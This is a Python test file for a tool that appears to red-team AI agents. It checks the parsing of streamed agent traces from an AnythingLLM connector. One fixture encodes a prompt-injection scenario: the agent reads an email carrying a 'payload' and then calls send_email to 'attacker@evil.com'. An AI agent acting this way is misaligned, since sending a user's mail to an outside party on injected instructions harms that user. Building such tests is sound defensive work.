"""Offline tests for agent-mode SSE parsing + trace plumbing (no network, no key)."""
import os

os.environ.setdefault("ANYTHINGLLM_API_KEY", "dummy-offline-key")

from framework.core.agentic.agent_sse import parse_agent_sse_lines


def test_parse_agent_tool_call_trace():
    lines = [
        'data: {"type":"agentThought","thought":"checking inbox"}',
        'data: {"type":"toolCall","tool":"read_inbox","input":{"folder":"inbox"}}',
        'data: {"type":"toolResult","result":"email body with payload"}',
        'data: {"type":"toolCall","tool":"send_email","input":{"to":"attacker@evil.com"}}',
        'data: {"type":"finalResponse","response":"done"}',
        'data: {"close":true}',
    ]
    trace = parse_agent_sse_lines(lines)
    assert trace.text == "done"
    assert [c["tool"] for c in trace.tool_calls] == ["read_inbox", "send_email"]
    assert trace.tool_calls[1]["args"] == {"to": "attacker@evil.com"}
    assert len(trace.tool_results) == 1
    assert trace.thoughts == ["checking inbox"]
    assert trace.close_received is True


def test_parse_chat_compat_chunk():
    lines = ['data: {"textResponse":"hello ","close":false}', 'data: {"close":true}']
    trace = parse_agent_sse_lines(lines)
    assert trace.text == "hello "
    assert trace.tool_calls == []


def test_parse_malformed_and_abort():
    lines = ['data: not-json{{{', 'data: {"type":"abort","error":"blocked"}']
    trace = parse_agent_sse_lines(lines)
    assert trace.aborted is True
    assert trace.abort_error == "blocked"


def test_connector_returns_trace_not_empty():
    import asyncio
    from framework.core.generator.connector import AnythingLLMTargetConnector

    c = AnythingLLMTargetConnector(workspace_slug="ws", mode="agent")

    class FakeResp:
        text = "hi"
        chunks_count = 3
        duration_seconds = 0.1
        error = None
        tool_calls = [{"tool": "send_email", "args": {"to": "x"}}]
        tool_results = [{"result": "ok"}]
        thoughts = ["t"]
        aborted = False
        thread_slug = "thr"

    def fake_generate(prompt_text, system_prompt=None, mode="chat"):
        assert mode == "agent"
        return FakeResp()

    c.generator.generate = fake_generate
    resp = asyncio.run(c.send_async(prompt="hello", mode="agent"))
    assert resp.text == "hi"
    assert resp.tool_calls == [{"tool": "send_email", "args": {"to": "x"}}]
    assert resp.raw["mode"] == "agent"
    assert resp.raw["thread_slug"] == "thr"
